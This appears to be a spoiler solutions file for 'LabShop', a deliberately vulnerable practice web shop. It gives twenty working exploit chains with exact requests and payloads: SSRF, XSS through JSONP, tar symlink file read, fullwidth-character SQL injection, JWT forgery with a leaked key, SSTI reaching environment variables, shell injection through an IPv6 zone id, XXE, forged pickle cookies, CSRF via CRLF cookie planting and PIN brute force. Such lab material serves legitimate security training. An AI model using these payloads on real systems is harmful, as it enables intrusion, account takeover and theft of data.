# LabShop (hard) - solutions (spoilers)

`$B` = base URL, `$HOST` = its host name. `$A` / `$BOB` = JWTs for alice / bob from `POST /login`.
`fw(s)` = the same text in fullwidth characters (U+FF01-U+FF5E). Every chain below was verified against the running container.

Shared building blocks:
- **Source map leak.** `/static/app.js` ends with `//# sourceMappingURL=app.js.map`. `/static/app.js.map` contains
  `src/config/dev.js` with the legacy JWT key (`kid: 'k1'`) and the remember-me key file path `/app/data/remember.key`.
  `app.js` also documents hidden flows (`checkService` -> `/_internal/healthcheck`, the change-password flow,
  share links, profile export/import, saved searches, file import, `/lang`, and widgets).
- **Arbitrary file read.** This is the traversal chain (#4).
- **Admin first factor.** You get it from the reset chain (#10) or the PIN chain (#20).
- Every file read and flag-bearing response only shows its own challenge's flag (other `FLAG{...}` values are redacted).

## 1. ssrf (3 steps)
1. `/fetch` decodes repeatedly and NFKC-normalizes, then resolves the host and blocks every non-global IP. Decimal,
   octal, IPv6-mapped and other tricks are therefore blocked. But a URL whose host equals the site's own `Host` is
   fetched over loopback (`127.0.0.1:8097`, hairpin).
2. `/_internal/healthcheck` only answers requests that come from 127.0.0.1 without proxy headers. The hairpin
   request satisfies this.
3. `service` is checked with `re.match('[a-z0-9_-]+')` (prefix only) and placed in `http://127.0.0.1:8098/<service>/health`.
   `flag?` turns the suffix into a query string: `/flag?/health`.
```
GET /fetch?url=https%3A%2F%2F$HOST%2F_internal%2Fhealthcheck%3Fservice%3Dflag%253F
```
The fetcher sends the raw path `/_internal/healthcheck?service=flag%3F`, so the service is `flag?`. The preview contains `{"flag": ...}`.

## 2. redirect
The value is decoded repeatedly and NFKC-normalized. Then `\` becomes `/`, CR/LF are rejected, and `//`, foreign
hosts and userinfo are refused. A TAB inside the value is not removed. Browsers strip TAB/CR/LF from URLs, so
`/<TAB>/evil` becomes `//evil`.
```
GET /go?next=/%09/evil.example        -> Location: /\t/evil.example
```

## 3. xss (4 parts)
1. The comment sanitizer is a real allowlist parser (no scripts, handlers or `javascript:`), but it keeps `data-*` attributes on `<span>/<div>`.
2. The page CSP is `script-src 'self'` (no inline). `/static/app.js` (allowed) runs `loadWidgets()`: every
   `[data-widget]` whose `data-src` starts with `/widgets/` gets a `<script src=data-src>`.
3. The prefix check runs on the raw string. The browser resolves dot segments, so `/widgets/../api/v1/stats.js`.
4. `/api/v1/stats.js?callback=` is same-origin JSONP, and `alert` is a valid callback name.
```
POST /comments  body=<span data-widget="x" data-src="/widgets/../api/v1/stats.js?callback=alert"></span>
```
Opening `/comments` runs `alert({...})`. A JSON POST returns the flag.

## 4. traversal (2 parts)
1. `POST /api/files/import` extracts a tar archive into `/app/files/u<uid>/`. Member *names* are checked (no
   absolute paths, no `..`), but symlink members are recreated with an unchecked `linkname`.
2. `/download` normalizes the name and checks containment with `os.path.normpath` (lexical, no symlink resolution).
   `open()` then follows the link.
```python
ti = tarfile.TarInfo("t"); ti.type = tarfile.SYMTYPE; ti.linkname = "/app/secret/flag_traversal.txt"
POST /api/files/import (Content-Type: application/x-tar, body = tar)  -> {"files":["u1/t"]}
GET  /download?file=u1/t
```
The same primitive reads `/app/data/remember.key` (#19). `/app/flags.txt` and the source files are not readable.

## 5. sqli (second-order, normalization order)
`/search?q=` is parameterized. Saved searches (`POST /api/search/saved`) pass a WAF on the *raw* value (blocks `'"`;`,
`--`, `/*`, `union`, `select`, `or`, `and`, ...). Then `'` is doubled, and *then* the value is NFKC-normalized and stored.
`/search?saved=<id>` concatenates the stored value into `LIKE '%...%'`. A fullwidth apostrophe `＇` (U+FF07) survives
the WAF and the escaping, and becomes `'` after NFKC. Fullwidth `ＵＮＩＯＮ ＳＥＬＥＣＴ` passes the keyword WAF.
```
q = "zz" + fw("'") + " " + fw("UNION") + " " + fw("SELECT") + " 1,name,1 FROM sqlite_master WHERE name LIKE " + fw("'")
POST /api/search/saved {"name":"t","q":q}   -> id;  GET /search?saved=<id>   -> table vault_xxxxxx
q = "zz＇ ＵＮＩＯＮ ＳＥＬＥＣＴ 1,secret,1 FROM vault_xxxxxx WHERE label LIKE ＇"
```

## 6. idor (share-link signature ambiguity)
`/api/notes/<id>` is owner-only (404 otherwise). Share links are `/shared/<id>.<exp>.<sig>` with
`sig = HMAC(key, str(id) + str(exp))` and no separator. A link for your own note `5X` (X = 1-9) has the same
signature as note `5` with expiry `X<exp>`, which is far in the future. Admin's flag note is id 5 (ids are sequential;
admin owns 5-6).
```
create notes as bob until one has id 51..59 (say 53)
POST /api/notes/53/share {"ttl":3600}   -> /shared/53.<exp>.<sig>
GET  /shared/5.3<exp>.<sig>
```

## 7. massassign (canonicalization / delimiter injection)
`PUT /api/profile` has a strict allowlist (no `role`). `GET /api/profile/export` returns the profile (including
`role`) plus `sig = HMAC(key, "&".join(k=v for sorted keys))`. `POST /api/profile/import` verifies the signature over the
same canonical string, built from the *submitted* keys. On failure it returns `string_to_sign`. It applies
`display_name, bio, email, role, currency` and ignores unknown keys. Values are not escaped, so you can move `&k=v`
pairs between fields:
```
PUT /api/profile {"bio":"b1&currency=USD&display_name=D1&email=e1@x.yz&role=admin&username=bob&zz="}
GET /api/profile/export   -> profile P, sig S
POST /api/profile/import {"sig":S,"profile":{"bio":"b1","currency":"USD","display_name":"D1","email":"e1@x.yz",
     "role":"admin","username":"bob",
     "zz":"&currency=<P.currency>&display_name=<P.display_name>&email=<P.email>&role=user&username=bob"}}
GET /api/admin
```
Both canonical strings are identical, so the signature verifies and `role=admin` is applied.

## 8. jwt (info leak, then retired key)
Tokens use `kid: k2` (strong random key). `alg` is pinned to HS256, and unknown `kid` values are rejected. The retired
key `k1` is still accepted for tokens with `iat` before the rotation (server start). The error message says so. The
k1 secret leaks in `/static/app.js.map`.
```
header  {"alg":"HS256","typ":"JWT","kid":"k1"}
payload {"sub":"admin","role":"admin","iat":<now-30 days>,"exp":<now+3600>}
sign with the k1 secret from the source map; GET /api/admin/jwt
```

## 9. otp (needs the admin first factor from #10 or #20)
Admin has SMS 2FA (code only in the server log, 5 tries per ticket). After a successful 2FA with
`remember_device:true`, the server sets `trusted_device=<id>`. On a later login it skips 2FA if that id exists at all.
The device is not bound to the user.
```
alice: POST /api/2fa/setup -> secret;  POST /api/2fa/enable {"code": TOTP(secret)}
       POST /login (alice) -> ticket;  POST /login/mfa {"ticket":..,"code":TOTP(secret),"remember_device":true} -> Set-Cookie trusted_device=D
admin: POST /login {"username":"admin","password":<from #10>}  Cookie: trusted_device=D   -> session + flag_otp
       (or POST /pin-login/ with the PIN from #20 and the same cookie)
```

## 10. reset (state machine)
The reset flow keeps server-side state per `rsid` cookie: request -> verify -> complete. Two weaknesses:
1. `/reset/verify` also accepts a *re-auth token* of the state's user. The web client uses this for "change password":
   `POST /api/account/reauth {password}` returns `reauth_token`.
2. A second `/reset/request` with the same `rsid` replaces the target user and token, but keeps `verified=1`.
```
(as alice) POST /api/account/reauth {"password":"alice-pass-1"}          -> reauth_token R
POST /reset/request {"username":"alice"}                                   -> Set-Cookie rsid=X
POST /reset/verify  {"token":R}               (Cookie rsid=X)              -> verified
POST /reset/request {"username":"admin"}      (Cookie rsid=X)
POST /reset/complete {"password":"pwned-admin-pass-1"}  (Cookie rsid=X)   -> flag; admin password is now known
```

## 11. upload (3 weaknesses)
1. Extension (last one, NFKC) must be png/jpg/jpeg/gif. Files go to `/uploads/<uuid>.<ext>` with the type taken from
   the extension, `nosniff` and a sandbox CSP. This path is safe.
2. The magic check is imghdr-style: JPEG is recognized by `JFIF`/`Exif` at offset 6. Text can match that.
3. The client-supplied part MIME only has to match `image/*` (so `image/svg+xml` passes). `/avatar/<username>` serves
   the file with that stored MIME and without CSP.
```
multipart file: filename="a.jpg", Content-Type: image/svg+xml,
body: <svg aJFIF="1" xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"></svg>
open /avatar/alice  -> image/svg+xml, script runs
```
The upload response contains the flag.

## 12. ssti (escape decoding after the blocklist, then the fmt filter)
The template engine supports `{{ expr|filter(args) }}`. Variable paths cannot start with `_`, and the raw template
is blocked if it contains `__` or words like `globals`, `environ`, `os`, `init`, `class`. String literals are decoded
with `unicode_escape` *after* the check. The `fmt` filter is `str.format(*args)`, and `user` is a Python object.
The error for an unknown filter lists `fmt`.
```
PUT /api/greeting {"template":"{{ \"{0.\\x5f\\x5finit\\x5f\\x5f.\\x5f\\x5f\\x67lobals\\x5f\\x5f[\\x6fs].\\x65nviron[FLAG_SSTI]}\"|fmt(user) }}"}
GET /greeting?format=json
```
(The literal template text is `{{ "{0.\x5f\x5finit\x5f\x5f.\x5f\x5f\x67lobals\x5f\x5f[\x6fs].\x65nviron[FLAG_SSTI]}"|fmt(user) }}`.)

## 13. cmdi (IPv6 scope id)
Host names must match a strict regex and are shell-quoted. Values that `ipaddress.ip_address()` accepts go into the
shell command unquoted. Python accepts any IPv6 zone id after `%` (anything except `%` and `/`). Only output lines that
start with an IP-like token are returned, and `/` is not allowed, so use `cd` and prefix the output with an IP:
```
GET /ping?host=::1%25;cd;cd ..;cd ..;cd app;cd secret;echo 1.2.3.4 $(cat flag_cmdi.txt)     (URL-encode it)
```

## 14. race (2 weaknesses)
1. The redeem endpoint has a 1 request / 3 s limiter keyed by the *session* (JWT `jti`), not the user. Log in N times.
2. Redemption is check, then sleep (0.4 s), then add credits, then insert into a UNIQUE table. The credit is applied before the
   unique insert fails, so parallel requests all add credits and most return 409.
```
8 x POST /login (bob) -> 8 tokens; fire 8 parallel POST /api/coupon/redeem {"code":"WELCOME10"}; GET /api/wallet
```

## 15. logic (snapshot mismatch + unit confusion)
Quantities are strict integers 1-10. Checkout requires the *profile* currency to be a payment currency
(USD/EUR/GBP/JPY/KRW). But the charge is computed with the currency *snapshotted on the cart* when the first item
was added, and the converted amount is subtracted from the USD balance. `/api/fx` lists XAU (0.00043).
```
DELETE /api/cart; PUT /api/profile {"currency":"XAU"}; POST /api/cart {"product_id":5,"qty":1}
PUT /api/profile {"currency":"USD"}; POST /api/checkout       -> charged 2.15
```

## 16. cors (glob to regex)
The trusted origins `https://partner.labshop.io` and `https://*.labshop.io` are turned into a regex by replacing `*`.
The dots are not escaped. `https://a-labshop.io` (a registrable domain) matches `https://[a-z0-9-]+.labshop.io`.
The endpoint needs `X-Requested-With: XMLHttpRequest`, so the browser sends a preflight. The preflight uses the same
check and allows the header.
```
on https://a-labshop.io:
fetch('$B/api/me/settings',{credentials:'include',headers:{'X-Requested-With':'XMLHttpRequest'}}).then(r=>r.json())
(check: curl -H 'Origin: https://a-labshop.io' -H 'X-Requested-With: XMLHttpRequest' -H "Authorization: Bearer $A" $B/api/me/settings)
```

## 17. csrf (3 parts)
Defenses: SameSite=Lax session, double-submit token (`csrf_token` must equal the `csrf` cookie), and the Origin must
match if present.
1. `/lang?set=` checks the value with `re.match` (prefix) and puts it raw into `Set-Cookie`. CRLF injection lets you
   add a header and plant `csrf=<known>`.
2. `/api/email` also accepts GET (query string). A top-level cross-site GET carries the Lax session cookie and sends no `Origin`.
```
victim visits attacker page:
  1. location = "$B/lang?set=en%0d%0aSet-Cookie:%20csrf=plantedtoken123;%20Path=/"
  2. location = "$B/api/email?email=attacker@evil.example&csrf_token=plantedtoken123"
```
The response contains the flag when the matched token was planted through `/lang` and the request was a GET.

## 18. xxe (3 parts)
1. The WAF decodes the body as UTF-8 (errors ignored) and blocks `<!DOCTYPE`/`<!ENTITY`/`SYSTEM "`. The XML
   parser honors the `encoding` declaration and BOM, so a UTF-16 body passes the WAF.
2. The SAX parser resolves external general entities (`file:` only).
3. Successful output is DLP-redacted. A non-numeric `<price>` gives an error message that quotes the value without redaction.
```python
body = ('<?xml version="1.0" encoding="UTF-16"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///app/secret/flag_xxe.txt">]>'
        '<items><item><name>a</name><price>&x;</price></item></items>').encode("utf-16")
POST /import (Content-Type: application/xml)   -> {"error": "invalid price value 'FLAG{xxe-...}' ..."}
```

## 19. deser (info leak -> file read -> forged pickle)
The remember-me cookie is `b64(pickle).b64(HMAC-SHA256(key))` with a correct comparison. The key is in
`/app/data/remember.key` (path from the source map). Read it with the traversal chain (#4), then sign your own
pickle (which can also run code when unpickled).
```python
key = <contents of /app/data/remember.key, stripped>
data = b64u(pickle.dumps({"u": "admin", "t": 1})); sig = b64u(hmac(key, data, sha256))
GET /session/restore   Cookie: remember=<data>.<sig>
```

## 20. ratelimit (limiter path mismatch)
`/pin-login` is limited per client IP (`CF-Connecting-IP` / socket address) and per normalized account (5 failures / 15 min).
The limiter compares the *raw* request path with `/pin-login`, while the router collapses slashes, strips trailing
`/` and lower-cases. `/pin-login/`, `//pin-login` and `/PIN-LOGIN` are not limited. The challenge from
`/pin-login/challenge` is valid for 120 s and can be reused (it is not single-use).
```
c = GET /pin-login/challenge (refresh every ~90 s)
for pin in 0000..9999: POST /pin-login/ {"username":"admin","pin":pin,"challenge":c}
```
On success the response has `flag_ratelimit` plus an MFA ticket. Continue with #9.

## Tool-check endpoints
- `/api/orders/<id>`: no owner check.
- `/api/public/orders/<id>`: same data, no auth.
- `/api/admin/stats`: HTTP 200 `{"error":"forbidden"}` for non-admins.
- `/account/email`: changes email, no CSRF token.
- `/api/me`: reflects any `Origin` with credentials.
- JWT: HS256, `Authorization: Bearer` or `token` cookie.
